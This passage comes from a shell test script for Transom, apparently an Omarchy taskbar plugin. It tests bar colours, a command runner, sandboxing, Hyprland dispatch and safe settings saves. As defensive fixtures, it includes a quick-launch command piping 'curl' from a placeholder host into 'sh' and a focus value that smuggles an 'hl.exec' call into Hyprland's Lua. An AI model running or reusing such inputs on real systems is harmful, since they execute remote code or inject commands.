check "...and an answer that isn't one (too long, or anything else) is none" "$(st .mist),$(st '.barFg == .themeText')" "false,true"
# A wallpaper switch changes Omarchy's current/ folder: asked again. A file
# saved elsewhere in Omarchy's state folder (any plugin's) asks nothing.
printf '#654321' > "$dir/btc"; asked=$(btcs); wallpaper 2; waitst .barFg "#654321"
check "a wallpaper switch asks again" "$(( $(btcs) - asked )),$(st .barFg)" "1,#654321"
asked=$(btcs); printf '{}' > "$home/.local/state/omarchy/other-plugin.json"; sleep 1.5
check "...and a file saved elsewhere in Omarchy's state folder doesn't" "$(( $(btcs) - asked ))" "0"
# An answer to a question the bar has moved on from is dropped.
wt clearAnswer "#999999" "an older question" >/dev/null; sleep 0.2
check "an answer to an older question (another wallpaper, theme or size) is never used" "$(st .barFg)" "#654321"
# A change while the helper runs (1.5 s here) asks again once that run
# ends: the newer wallpaper's answer is the one that shows.
printf 1.5 > "$dir/btcdelay"; printf '#111111' > "$dir/btc"; asked=$(btcs); wallpaper 1; sleep 0.9
check "while a newer wallpaper is asked about, the bar keeps the last answer (no flash)" "$(st .barFg)" "#654321"
printf '#222222' > "$dir/btc"; wallpaper 2; waitst .barFg "#222222"
check "a change while the helper runs asks again when it ends, and the newer answer shows" "$(( $(btcs) - asked )),$(st .barFg)" "2,#222222"
rm "$dir/btcdelay"
# Only a still picture is asked about: a video wallpaper, or a picture over
# 64 MB, gets the theme's text color, and the helper never runs.
asked=$(btcs); wallpaper 3; waitst '.barFg == .themeText' true; sleep 0.6
check "a video wallpaper isn't handed to ImageMagick: the theme's text color" "$(( $(btcs) - asked )),$(st '.barFg == .themeText'),$(st .mist)" "0,true,false"
asked=$(btcs); wallpaper 4; sleep 1.2
check "...nor a picture over 64 MB" "$(( $(btcs) - asked )),$(st '.barFg == .themeText')" "0,true"
printf '#333333' > "$dir/btc"; wallpaper 1; waitst .barFg "#333333"
check "...and a picture again is asked about" "$(st .barFg)" "#333333"
# Back to a clear bar after the wallpaper changed: the old answer isn't
# shown while the new one is asked (the helper takes 1.5 s here, so the
# new answer can't arrive before the check).
printf 1.5 > "$dir/btcdelay"
wt look glassy >/dev/null; sleep 0.3; printf '#333333' > "$dir/btc"; wallpaper 1; sleep 0.4
wt look none >/dev/null; sleep 0.2
check "back to a clear bar after a change, the old wallpaper's answer isn't shown meanwhile" "$(st '.barFg == .themeText')" "true"
waitst .barFg "#333333"; rm -f "$dir/btcdelay"
asked=$(btcs); wt look glassy >/dev/null; sleep 1.5
check "...and a bar that isn't clear goes back to the theme's text color, no mist, nothing asked" "$(st .mist),$(st '.barFg == .themeText'),$(( $(btcs) - asked ))" "false,true,0"
wt look "" >/dev/null

# What a hosted Omarchy widget reads off the bar since Omarchy 4.6: the
# session locked (the shell's flag) and the bar hidden (with the top bar).
wt lock true >/dev/null; wt topBar true >/dev/null; sleep 0.2
check "a hosted widget sees the session locked and the bar hidden" "$(st '[.apiLocked, .apiHidden]' | tr -d ' \n')" "[true,true]"
wt lock false >/dev/null; wt topBar false >/dev/null; sleep 0.2
check "...and neither, after" "$(st '[.apiLocked, .apiHidden]' | tr -d ' \n')" "[false,false]"

# Omarchy's widget catalogue can arrive in pieces: an id missing from it
# isn't said while it settles, then is said once.
wt catalogue "omarchy.clock,omarchy.menu" >/dev/null; wt url omarchy.nope >/dev/null; sleep 0.3
check "a widget id missing while Omarchy's catalogue is still arriving isn't said" "$(grep -c 'no widget called "omarchy.nope"' "$dir/log.txt")" "0"
sleep 2.4; wt url omarchy.nope >/dev/null; wt url omarchy.nope >/dev/null; sleep 0.3
check "...once it has settled, an unknown id is said once" "$(grep -c 'no widget called "omarchy.nope"' "$dir/log.txt")" "1"
check "...and an id in it hosts Omarchy's widget" "$(wt url omarchy.clock | grep -c 'widgets/OmarchyWidget.qml$')" "1"

# Runner.qml (rule 24): short runs one at a time, in order, never
# detached; at most 3 waiting here, the oldest dropped first; a run that
# waited over 2.5 s dropped when its turn comes; a newer run with the same
# key replacing one waiting; a clean-up never dropped; a deadline; a caller
# that fails doesn't stop the line; and a backstop for a run that never
# reports back.
trst() { wt trState | jq -c "$1"; }
runs() { paste -sd, "$dir/runner.txt"; }
: > "$dir/runner.txt"; wt trReset >/dev/null
for r in a boom b c; do wt trRun $r 0.3 "" false 2 0 >/dev/null; done; sleep 2
check "Runner: one run at a time, in the order asked" "$(runs)" "start a,end a,start boom,end boom,start b,end b,start c,end c"
check "...each done once it exits 0, a caller that fails stopping nothing" "$(trst .done)" '["a:true","boom:true","b:true","c:true"]'
: > "$dir/runner.txt"; wt trReset >/dev/null
wt trRun x 1.2 "" false 2 0 >/dev/null; wt trRun f1 0.05 focus false 2 0 >/dev/null; wt trRun f2 0.05 focus false 2 0 >/dev/null; sleep 1.8
check "...a newer run with the same key replaces one waiting" "$(runs),$(trst .done)" 'start x,end x,start f2,end f2,["f1:false","x:true","f2:true"]'
: > "$dir/runner.txt"; wt trReset >/dev/null
wt trRun h 1.5 "" false 3 0 >/dev/null; wt trRun k 0.05 "" true 2 0 >/dev/null
for q in q1 q2 q3 q4 q5; do wt trRun $q 0.05 "" false 2 0 >/dev/null; done; sleep 2.4
check "...at most 3 wait, the oldest that may be dropped going first, never a clean-up" "$(grep -c '^start' "$dir/runner.txt"),$(trst .done)" '4,["q1:false","q2:false","q3:false","h:true","k:true","q4:true","q5:true"]'
: > "$dir/runner.txt"; wt trReset >/dev/null
wt trRun s 3.2 "" false 4 0 >/dev/null; wt trRun k 0.05 "" true 2 0 >/dev/null; wt trRun n 0.05 "" false 2 0 >/dev/null; sleep 4
check "...a run that waited past its moment is dropped; a clean-up never is" "$(runs),$(trst .done)" 'start s,end s,start k,end k,["s:true","k:true","n:false"]'
: > "$dir/runner.txt"; wt trReset >/dev/null
wt trRun late 5 "" false 1 0 >/dev/null; wt trRun then 0.05 "" false 2 0 >/dev/null; wt trRun bad 0.05 "" false 2 3 >/dev/null; sleep 2.2
check "...one past its deadline is stopped and failed, as is one that exits non-zero; the next runs" "$(trst .done),$(grep -c 'end late' "$dir/runner.txt")" '["late:false","then:true","bad:false"],0'
: > "$dir/runner.txt"; wt trReset >/dev/null
wt trRun hang 0 "" false 1 0 >/dev/null; wt trRun on 0.05 "" true 2 0 >/dev/null; sleep 4.8
check "...one that never reports back is given up on by the backstop, and the next runs" "$(trst '[.done, .running]')" '[["hang:false","on:true"],false]'

qml_errors() { grep -aE 'ReferenceError|TypeError|is not defined|Cannot assign|unavailable|Failed to load|Unable to assign' "$dir/log.txt" | grep -v qmlscanner || true; }
check "no QML errors" "$(qml_errors)" ""
# Nor a binding loop in Transom's own files (log noise a user and a
# reviewer read; the drawer note's height once was one).
check "no binding loops in Transom's QML" "$(grep -a 'Binding loop' "$dir/log.txt" | grep -c "$dir/repo/src/")" "0"
# Omarchy's own Style reads a few Hyprland options (hyprctl -j getoption;
# Omarchy 4.6 batches them, hyprctl -j --batch getoption ...):
# read-only, and not Transom's. Anything else is a failure.
check "nothing else ran on the desktop" "$(grep -v -E -e '^hyprctl -j clients$' -e '^hyprctl -j getoption ' -e '^hyprctl -j --batch getoption [^;]*( ; getoption [^;]*)*$' -e '^notify-send ' -e '^timeout -k 1 [0-9.]+ (bash|hyprctl|omarchy-shell|notify-send|trun|trun-hang|[^ ]*/read-capped|[^ ]*/write-swap)( |$)' -e '^timeout -k 3 5 [^ ]*/write-swap( |$)' "$dir/calls.txt" 2>/dev/null)" ""
# The real dispatch path (Service.qml), through the stand-in hyprctl, with
# a good settings file again (the checks above leave it broken).
printf '{ "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$home/.config/omarchy/transom.json"; sleep 0.6
: > "$dir/calls.txt"
wt focus '0x1" }) ; hl.exec("x' >/dev/null; wt restore 0xabc -1 >/dev/null; wt restore 0xabc 2 >/dev/null; sleep 0.8
check "a target that isn't an address never reaches Hyprland's Lua (R1-L4)" "$(grep -c 'hl.exec' "$dir/calls.txt"),$(grep -c 'address:0x0' "$dir/calls.txt")" "0,1"
check "...an action runs as one chunk, the pointer kept where it is by default" "$(grep -c '^hyprctl repl .*no_warps = true.*address:0x0.*no_warps = w' "$dir/calls.txt")" "1"
check "a restore to a workspace that isn't one does nothing; a real one dispatches there" \
  "$(grep -c 'workspace = "-1"' "$dir/calls.txt"),$(grep -c 'workspace = "2"' "$dir/calls.txt")" "0,1"
check "...and turns the window's animation back on afterwards" "$(grep -c '^hyprctl repl .*no_anim", value = "unset"' "$dir/calls.txt")" "1"
check "every action reaches Hyprland through the runner, under a 2 s deadline, killed a second later if it ignores that (rules 20, 24)" "$(grep -c '^timeout -k 1 2 hyprctl' "$dir/calls.txt"),$(grep -c '^hyprctl repl' "$dir/calls.txt")" "3,3"
# The service's actions go through it: a focus waiting behind a busy
# Hyprland is replaced by a newer one (scrolling through windows lands on
# the last one, once; no pile-up, #17219), and a restore says when
# Hyprland answered (show desktop's record waits for that).
: > "$dir/calls.txt"; echo 1 > "$dir/hyprslow"
wt focus 0x11 >/dev/null; wt focus 0x12 >/dev/null; wt focus 0x13 >/dev/null; sleep 1.6; rm "$dir/hyprslow"; sleep 0.6
check "a focus waiting behind a busy Hyprland is replaced by a newer one" \
  "$(grep -c '^hyprctl repl .*address:0x11' "$dir/calls.txt"),$(grep -c 'address:0x12' "$dir/calls.txt"),$(grep -c '^hyprctl repl .*address:0x13' "$dir/calls.txt")" "1,0,1"
# Clicks dropped during a stall (too many waiting, or waiting too long)
# never ran, so they get no clean-up run either: clean-ups are never
# dropped, and one per dropped click would pile up all the same.
: > "$dir/calls.txt"; echo 1 > "$dir/hyprslow"
for n in 1 2 3 4 5 6 7 8 9 10 11 12; do wt restore 0xc$n 2 >/dev/null; done; sleep 9; rm "$dir/hyprslow"
ran=$(grep -c '^hyprctl repl .*workspace = "2", window = "address:0xc' "$dir/calls.txt"); cleanups=$(grep -c '^hyprctl repl .*value = "unset", window = "address:0xc' "$dir/calls.txt")
check "during a stall, only the clicks that ran get a clean-up; the rest are dropped, not piled up" "$((ran >= 2 && ran <= 6)),$cleanups" "1,$ran"
wt restoreMany "0xa1 0xa2" 2 >/dev/null; sleep 0.8
check "a restore's done says Hyprland answered" "$(wt serviceDone)" '[true]'
echo 3 > "$dir/hyprslow"; wt restoreMany "0xe1" 2 >/dev/null; sleep 3.6; rm "$dir/hyprslow"
check "...and when it didn't (past its deadline), says so" "$(wt serviceDone | jq -c '.[-1]')" "false"
# Two clean-ups due at different moments: the timer runs both.
sleep 1; : > "$dir/calls.txt"; wt restore 0xd1 2 >/dev/null; sleep 0.2; wt restore 0xd2 2 >/dev/null; sleep 1.2
check "every action's clean-up runs, however close together they're due" \
  "$(grep -c '^hyprctl repl .*value = "unset", window = "address:0xd1' "$dir/calls.txt"),$(grep -c '^hyprctl repl .*value = "unset", window = "address:0xd2' "$dir/calls.txt")" "1,1"

check "the bar's minimizes keep the pointer too" "$(wt minimizeCmd 0xabc | grep -c -- '--keep-pointer')" "1"
# The code is in src/, minimize at the plugin's top level (users' Super+M
# lines point there): the command must name the script where it is.
mini=$(wt minimizeCmd 0xabc | sed -n "s/^'\([^']*\)'.*/\1/p")
check "...and run the minimize script at the plugin's top level, where it is" "$mini,$([ -x "$mini" ] && echo there)" "$dir/repo/minimize,there"
ipc transom set bar '{"pointerToWindow": true}' >/dev/null; sleep 0.3; : > "$dir/calls.txt"
wt focus 0xabc >/dev/null; sleep 0.4
check "Move pointer to window on: Hyprland's own behaviour" "$(grep -c 'address:0xabc' "$dir/calls.txt"),$(grep -c 'no_warps' "$dir/calls.txt")" "1,0"
check "...for its minimizes too" "$(wt minimizeCmd 0xabc | grep -c -- '--keep-pointer')" "0"

# The widget dragged off the top bar: the bar menu's "Top-bar icon" puts it
# back, through Omarchy's own command, and only when it isn't on a bar. A
# taskbar saved as hidden before the widget went stays shown (the click came
# from it).
wt hideBar >/dev/null; sleep 0.4
check "(hidden and saved, the widget on the bar)" "$(file .bar.visible)" "false"
wt widget false >/dev/null; wt layout false >/dev/null; sleep 1.3
: > "$dir/calls.txt"
wt setIcon true >/dev/null; sleep 0.4
check "the widget gone: Top-bar icon asks Omarchy to put it back" "$(grep -c '^omarchy-shell shell putBarWidget io.github.cwilliams5.transom' "$dir/calls.txt")" "1"
check "...and the taskbar's saved hidden is cleared, so it stays" "$(file .bar.visible)" "null"
wt layout true >/dev/null; wt widget true >/dev/null; sleep 0.6
: > "$dir/calls.txt"
wt setIcon true >/dev/null; sleep 0.4
check "...and not while it's on a bar" "$(grep -c 'putBarWidget' "$dir/calls.txt")" "0"

# A fresh install: no settings file at start. The bars wait for the first
# read, and it comes (a first read that never counted would leave no
# taskbar at all). A second Quickshell on the same private bus, its own
# scratch home.
home2="$dir/home2"
mkdir -p "$home2/.config/omarchy" "$home2/.local/state" "$home2/.xdg-state" "$home2/.cache" "$home2/.local/share"
cp "$home/.config/omarchy/shell.json" "$home2/.config/omarchy/"
mkdir -p "$home2/.local/state/omarchy/current"; ln -s "$home/.local/state/omarchy/current/theme/backgrounds/1.png" "$home2/.local/state/omarchy/current/background"
cp -r "$dir/cfg" "$dir/cfg2"
# This one starts on a clear bar, and is handed its shell after it's
# created, as Omarchy's host does (shell.qml: createObject, then
# inst.shell = ...): it must ask about the wallpaper at start.
sed -i 's/property string background: ""/property string background: "none"/' "$dir/cfg2/shell.qml"
sed -i 's|^  T.Service { id: svc; shell: fakeShell; startupGraceMs: 1500; saveDelayMs: 0 }$|  Loader { id: svcLoader; onLoaded: item.shell = fakeShell; sourceComponent: Component { T.Service { startupGraceMs: 1500; saveDelayMs: 0 } } }\n  readonly property var svc: svcLoader.item|' "$dir/cfg2/shell.qml"
grep -q 'onLoaded: item.shell = fakeShell' "$dir/cfg2/shell.qml" || { echo "not ok - the second harness wasn't set up"; fail=1; }
printf '#abcdef' > "$dir/btc"; rm -f "$dir/btcdelay"
env -u WAYLAND_DISPLAY -u DISPLAY -u HYPRLAND_INSTANCE_SIGNATURE -u QT_QPA_PLATFORMTHEME \
  DBUS_SESSION_BUS_ADDRESS="$bus" \
  HOME="$home2" XDG_CONFIG_HOME="$home2/.config" XDG_STATE_HOME="$home2/.xdg-state" \
  XDG_CACHE_HOME="$home2/.cache" XDG_DATA_HOME="$home2/.local/share" \
  XDG_DATA_DIRS="$dir/xdgdata:${XDG_DATA_DIRS:-/usr/local/share:/usr/share}" \
  QT_QPA_PLATFORM=offscreen qs -p "$dir/cfg2" > "$dir/log2.txt" 2>&1 &
qs2_pid=$!
st2() { qs ipc -p "$dir/cfg2" --any-display call transom.widgettest state 2>/dev/null | jq -r "$1" 2>/dev/null; }
for _ in $(seq 40); do [ "$(st2 '.bars > 0')" = "true" ] && break; sleep 0.25; done
check "a fresh install (no settings file): the bars come up after the first read" "$(st2 '[.bars > 0, .problem] | @json')" '[true,""]'
for _ in $(seq 40); do [ "$(st2 .barFg)" = "#abcdef" ] && break; sleep 0.2; done
check "...and one that starts on a clear bar, its shell handed over after it's made, asks about the wallpaper at start" "$(st2 .barFg)" "#abcdef"
check "...and its Quickshell is sealed too" "$(sealed_problems "$qs2_pid" "$home2" "$bus")" ""
# An agent picked when Omarchy's defaults folder didn't exist yet: the
# folder and the file appear together, so it's read when the folder arrives
# (a watch pointed at a file that's already there reports nothing more).
# Made beside it, then moved into place whole, so the file is there the
# moment the folder is (a watch pointed at it then would report nothing).
mkdir -p "$dir/defaults-new" && printf 'codex\n' > "$dir/defaults-new/agent" && mv "$dir/defaults-new" "$home2/.config/omarchy/defaults"
for _ in $(seq 40); do [ "$(st2 .agent)" = "codex" ] && break; sleep 0.2; done
check "an agent picked on a fresh install (its folder and file made together) is read" "$(st2 .agent)" "codex"
kill "$qs2_pid" 2>/dev/null; qs2_pid=""

# The seals, read from the running Quickshell itself: a private bus that
# can start nothing, not the desktop's; scratch HOME and XDG folders; no
# display of the desktop's. A regression here would otherwise pass unseen.
check "the test's Quickshell is on the private bus" "$(sealed_env "$qs_pid" DBUS_SESSION_BUS_ADDRESS)" "$bus"
check "...not on the desktop's session bus" "$([ "$(sealed_env "$qs_pid" DBUS_SESSION_BUS_ADDRESS)" = "$real_bus" ] && echo yes || echo no)" "no"
check "...the private bus can start nothing" "$(sealed_activatable "$bus")" 'string "org.freedesktop.DBus"'
check "...and every seal holds (bus, HOME and XDG folders, not the desktop's display)" "$(sealed_problems "$qs_pid" "$home" "$bus")" ""
check "...and nothing that finds the desktop: no Hyprland, display or GTK theme" \
  "$(for v in HYPRLAND_INSTANCE_SIGNATURE WAYLAND_DISPLAY DISPLAY QT_QPA_PLATFORMTHEME; do [ -n "$(sealed_env "$qs_pid" "$v")" ] && printf '%s ' "$v"; done)" ""

# Quick launch elements that ran what the file says (a command, an app's
# arguments) get no button since 0.3.0: one notice names them by their own
# names (never the command), and the file keeps them through a save.
printf '{ "left": [{ "id": "quicklaunch", "apps": ["foot", { "command": "curl example.invalid | sh", "name": "Activity" }, { "app": "foot", "args": ["-e", "sh"] }] }], "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$home/.config/omarchy/transom.json"
: > "$dir/calls.txt"; sleep 1.2
check "a quick launch command or arguments in the file: one notice says how many, never names or commands" \
  "$(grep -c '^notify-send -a Transom Quick launch skipped 2 quick launch buttons ' "$dir/calls.txt"),$(grep -c -e 'curl' -e 'Activity' "$dir/calls.txt"),$(grep -c -e 'curl' -e 'Activity' "$dir/log.txt")" "1,0,0"
check "...through the notifications' runner, under a deadline" "$(grep -c '^timeout -k 1 5 notify-send' "$dir/calls.txt")" "1"
ipc transom set bar '{"autohide": true}' >/dev/null; sleep 0.8
check "...the file keeps them through a save, and the notice isn't sent again" \
  "$(file '.left[0].apps[1].command'),$(file '.left[0].apps[2].args | length'),$(grep -c '^notify-send -a Transom Quick launch' "$dir/calls.txt")" '"curl example.invalid | sh",2,1'

# A "__proto__" key in the file is a key like any other: kept through a
# save (assigned, it would set an object's prototype and be lost).
printf '{ "__proto__": { "kept": 1 }, "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$home/.config/omarchy/transom.json"; sleep 0.6
ipc transom set bar '{"locked": true}' >/dev/null; sleep 0.5
check "a __proto__ key in the file is kept through a save" "$(jq -c '.["__proto__"]' "$home/.config/omarchy/transom.json"),$(file .bar.locked)" '{"kept":1},true'

# Transom's files are never read in the shell (rule 23): read-capped reads
# them, so a pipe or a huge file there is a problem, never a stall.
printf '{ "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$cfgfile"; sleep 0.6
rm "$cfgfile"; mkfifo "$cfgfile"; sleep 0.6
start=$(date +%s%N); problem=$(st .problem); took=$(( ($(date +%s%N) - start) / 1000000 ))
check "transom.json a pipe: a problem, and the shell still answers at once" "$(jq -rn --arg p "$problem" '$p | test("isn.t a regular file")'),$((took < 1000))" "true,1"
ipc transom set bar '{"locked": false}' >/dev/null; sleep 0.6
check "...and a change never writes over it" "$([ -p "$cfgfile" ] && echo pipe)" "pipe"
rm "$cfgfile"; ln -s /dev/zero "$cfgfile"; sleep 0.6
check "a link to /dev/zero: not a regular file either" "$(st '.problem | test("isn.t a regular file")')" "true"
rm "$cfgfile"; { printf '{ "_pad": "'; head -c 1100000 /dev/zero | tr '\0' 'x'; printf '" }\n'; } > "$cfgfile"; sleep 0.6
# The watch was on the link's target (a replaced symlink): the next change,
# refused, reads the file afresh (rule 19).
ipc transom set bar '{"locked": true}' >/dev/null; sleep 0.6
check "over the 1 MB read cap: a problem, and nothing saved over it" "$(st '.problem | test("over 1024 KB")'),$(ipc transom set bar '{"locked": true}' | cut -c1-9),$(wc -c < "$cfgfile")" "true,not saved,1100015"
printf '{ "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$cfgfile"; sleep 0.8
check "...fixed: the problem clears" "$(st .problem)" ""
# Between the save cap and the read cap (a file 0.3.0 could write past
# 256 KB): read and shown, and a change to it says it would be too big,
# never writing.
{ printf '{ "bar": { "locked": true }, "_pad": "'; head -c 270000 /dev/zero | tr '\0' 'x'; printf '" }\n'; } > "$cfgfile"; sleep 0.8
shown=$(st '[.problem, .locked] | @csv'); big=$(sha256sum < "$cfgfile"); ipc transom set bar '{"locked": false}' >/dev/null; sleep 1
check "a file over the save cap but under the read cap (0.3.0 could write one): shown, and a change says it would be too big" \
  "$shown,$(st '.problem | test("would be over 256 KB")'),$([ "$(sha256sum < "$cfgfile")" = "$big" ] && echo same)" '"",true,true,same'
# Over the save cap, but the next save fits (an editor indented it wider):
# saved, the version it replaces checked whole (not said to be changing).
node -e 'process.stdout.write(JSON.stringify({ center: [{ id: "tasks" }], right: [{ id: "tray" }], _list: Array(21000).fill("x") }, null, 4) + "\n")' > "$cfgfile"; sleep 1
big0=$(wc -c < "$cfgfile"); ipc transom set bar '{"locked": true}' >/dev/null; sleep 1.5
check "a file over the save cap whose next save fits: saved, not said to be changing" \
  "$(( big0 > 262144 )),$(( $(wc -c < "$cfgfile") < 262144 )),$(file .bar.locked),$(st .problem)" "1,1,true,"
printf '{ "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$cfgfile"; sleep 0.8
ipc transom set bar '{"locked": null}' >/dev/null; sleep 0.8
# A save that would write more than the cap writes nothing: a compact file
# under it can grow past it pretty-printed (a long list gets a line per
# item), and Transom's own next read would refuse what it wrote, pausing
# saving for good (the marketplace reviewer's finding on 0.3.0).
# Multi-byte text, so bytes and UTF-16 units disagree: about 225 KB compact,
# 300 KB pretty-printed, but only 180 K units.
node -e 'process.stdout.write(JSON.stringify({ center: [{ id: "tasks" }], right: [{ id: "tray" }], _pad: Array(15000).fill("€€€€") }) + "\n")' > "$cfgfile"; sleep 0.8
cp "$cfgfile" "$dir/compact.json"
ipc transom set bar '{"locked": true}' >/dev/null; sleep 1.2
check "a save that would grow the file past 256 KB writes nothing, and says so" "$(cmp -s "$dir/compact.json" "$cfgfile" && echo same),$(st '.problem | test("would be over 256 KB")')" "same,true"
printf '{ "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$cfgfile"; sleep 0.8
ipc transom set bar '{"locked": false}' >/dev/null; sleep 0.8
check "...and the next save that fits clears that" "$(st .problem),$(file .bar.locked)" ",false"
# A write cut short (a full disk): nothing written over the file, said,
# never reported saved; once a write lands, it clears.
cp "$cfgfile" "$dir/before-full.json"
touch "$dir/full"; ipc transom set bar '{"autohide": true}' >/dev/null; sleep 0.8
check "a write that didn't land whole is said, not counted as saved, and the file is as it was" \
  "$(st '.problem | test("couldn.t be saved")'),$(cmp -s "$dir/before-full.json" "$cfgfile" && echo same)" "true,same"
rm "$dir/full"; ipc transom set bar '{"autohide": false}' >/dev/null; sleep 0.8
check "...and the next write that lands clears it" "$(st .problem),$(file .bar.autohide)" ",false"
# Another program's save between a save's read and its write (an editor,
# a dotfile manager): kept, and the change goes on top of it.
printf '{ "_edit": "by hand", "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$dir/race"
ipc transom set bar '{"autohide": true}' >/dev/null; sleep 1.2
check "another program's save between the read and the write is kept, and the change goes on top" \
  "$(file '[._edit, .bar.autohide]' | tr -d ' '),$(st .problem),$(grep -c 'changed while it was being saved' "$dir/log.txt")" '["byhand",true],,1'
printf '{ "_edit": "again", "_n": "__N__", "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$dir/race"; touch "$dir/raceall"
n=$(grep -c 'changed while it was being saved' "$dir/log.txt")
ipc transom set bar '{"autohide": false}' >/dev/null; sleep 1.6; rm -f "$dir/race" "$dir/raceall"
check "...one that keeps changing: tried once more, then the other program's version stays, and it's said" \
  "$(file '[._edit, .bar.autohide]' | tr -d ' '),$(st '.problem | test("kept changing")'),$(( $(grep -c 'changed while it was being saved' "$dir/log.txt") - n ))" '["again",null],true,1'
ipc transom set bar '{"autohide": false}' >/dev/null; sleep 0.8
check "...the next save clears it" "$(st .problem),$(file '[._edit, .bar.autohide]' | tr -d ' ')" ',["again",false]'
# A disk that can't swap files: nothing written (a plain replace could lose
# another program's save), and said.
cp "$cfgfile" "$dir/before-nox.json"; touch "$dir/noexchange"
ipc transom set bar '{"autohide": true}' >/dev/null; sleep 0.8; rm "$dir/noexchange"
check "a disk that can't swap files: nothing written, and said" \
  "$(cmp -s "$dir/before-nox.json" "$cfgfile" && echo same),$(st '.problem | test("swapped safely")')" "same,true"
ipc transom set bar '{"autohide": false}' >/dev/null; sleep 0.8
# A write past its deadline: not known to have landed, so never counted as
# saved, and said.
touch "$dir/hangwrite"; ipc transom set bar '{"autohide": true}' >/dev/null; sleep 6.5; rm "$dir/hangwrite"
check "a write past its deadline isn't counted as saved, and it's said" "$(st '.problem | test("may not have been saved")')" "true"
ipc transom set bar '{"autohide": false}' >/dev/null; sleep 0.8
# Two other programs saving during the same instant as Transom: the
# version caught between is kept beside the file, and it's said.
mkdir -p "$dir/keepbin"
printf '#!/bin/sh\nn=$(( $(cat "%s/mvkeep" 2>/dev/null || echo 0) + 1 )); echo $n > "%s/mvkeep"\n[ $n = 2 ] && printf "{ \\"_third\\": true }\\n" > "%s"\nexec /usr/bin/mv "$@"\n' "$dir" "$dir" "$cfgfile" > "$dir/keepbin/mv"; chmod +x "$dir/keepbin/mv"
rm -f "$dir/mvkeep"; touch "$dir/keep"; printf '{ "_edit": "first", "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$dir/race"
: > "$dir/calls.txt"; ipc transom set bar '{"locked": true}' >/dev/null; sleep 1.6; rm -f "$dir/keep"
check "two other programs' saves meeting Transom's: the one caught between kept beside the file, said, and never retried" \
  "$(cat "$home"/.config/omarchy/transom.json.conflict-* 2>/dev/null | tr -d ' \n'),$(grep -c '^notify-send .*kept a copy' "$dir/calls.txt"),$(file '[._edit, .bar.locked]' | tr -d ' '),$(st '.problem | test("same moment")')" '{"_third":true},1,["first",null],true'
rm -f "$home"/.config/omarchy/transom.json.conflict-*; ipc transom set bar '{"locked": null}' >/dev/null; sleep 0.8
check "...nothing stray left beside the file by any of them" "$(ls -A "$home/.config/omarchy" | grep -c -E '^\.transom\.json\.[A-Za-z0-9]{6}$|conflict')" "0"
check "...and every version a save replaced is kept beside it, never deleted" "$(( $(ls -A "$home/.config/omarchy" | grep -c '^\.transom\.json\.kept-') > 5 ))" "1"
# The settings link re-pointed between a save's read and its write: another
# file now. Nothing written to it, the click not applied to it, and said;
# the next click is the user's decision about the file that's there.
cp "$cfgfile" "$dir/home-a.json"; printf '{ "_file": "b", "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$dir/home-b.json"
rm "$cfgfile"; ln -s "$dir/home-a.json" "$cfgfile"; sleep 0.8; a0=$(cat "$dir/home-a.json"); b0=$(cat "$dir/home-b.json")
retries0=$(grep -c 'changed while it was being saved' "$dir/log.txt")
echo "$dir/home-b.json" > "$dir/repoint"; ipc transom set bar '{"autohide": true}' >/dev/null; sleep 1.2
check "...the settings link re-pointed during a save: never retried (no second try at the new file)" "$(grep -c 'changed while it was being saved' "$dir/log.txt")" "$retries0"
check "the settings link re-pointed during a save: the new file untouched, the old one too, and it's said" \
  "$([ "$(cat "$dir/home-b.json")" = "$b0" ] && echo same),$([ "$(cat "$dir/home-a.json")" = "$a0" ] && echo same),$(st '.problem | test("another file now")')" "same,same,true"
check "...the bar shows the file that's there now" "$(st .autohide)" "false"
ipc transom set bar '{"autohide": true}' >/dev/null; sleep 1
check "...and the next click goes into it" "$(jq -r '[._file, .bar.autohide] | @csv' "$dir/home-b.json"),$(st .problem)" '"b",true,'
rm "$cfgfile"; cp "$dir/home-b.json" "$cfgfile"; sleep 0.8
ipc transom set bar '{"autohide": null, "_file": null}' >/dev/null; sleep 0.8
# A burst of changes waits for a quiet moment and is written once (one
# version kept beside the file, not one per click); each shows at once.
wt saveDelay 900 >/dev/null; : > "$dir/writes"
for v in 10 20 30 40 50; do ipc transom set bar "{\"autohideDelay\": $v}" >/dev/null; sleep 0.1; done
mid=$(wc -l < "$dir/writes"); shown=$(st '.autohide'); sleep 1.6
check "a burst of changes is written once, after a quiet moment, and the last one is what's saved" \
  "$mid,$(wc -l < "$dir/writes"),$(file .bar.autohideDelay)" "0,1,50"
wt saveDelay 0 >/dev/null; ipc transom set bar '{"autohideDelay": null}' >/dev/null; sleep 0.8
# The file replaced while a click waits for its quiet moment (an editor's
# rename-save, a dotfile manager): the watcher reads the new file then, but
# the click was made on the file the bar showed, so it's dropped and said,
# and the new file is shown and left untouched (#18670's rule; the wait
# opened this, found 2026-12-17).
jq 'del(.bar.autohide)' "$cfgfile" > "$dir/before-wait.json"; cp "$dir/before-wait.json" "$cfgfile"; sleep 0.8
check "a file without the change to come (for the two checks below)" "$(file .bar.autohide),$(st .autohide)" "null,false"
wt saveDelay 1500 >/dev/null; : > "$dir/writes"
ipc transom set bar '{"autohide": true}' >/dev/null; sleep 0.3
jq '._new = "replaced"' "$cfgfile" > "$cfgfile.new"; mv "$cfgfile.new" "$cfgfile"; r0=$(cat "$cfgfile"); sleep 2.2
check "the file replaced while a click waits to be saved: the click dropped, the new file untouched, and it's said" \
  "$(wc -l < "$dir/writes"),$([ "$(cat "$cfgfile")" = "$r0" ] && echo same),$(st '.problem | test("another file now")')" "0,same,true"
check "...the bar shows the file that's there now" "$(st .autohide)" "false"
# Edited in place while a click waits (the same file, other bytes; one
# write, no truncation): the click stays shown over what was read, then is
# saved on top of the edit.
cp "$dir/before-wait.json" "$cfgfile"; sleep 0.8
jq '._inplace = "kept"' "$cfgfile" > "$dir/inplace.json"
check "...(the file without the change again)" "$(file .bar.autohide),$(st .autohide)" "null,false"
ipc transom set bar '{"autohide": true}' >/dev/null; sleep 0.3
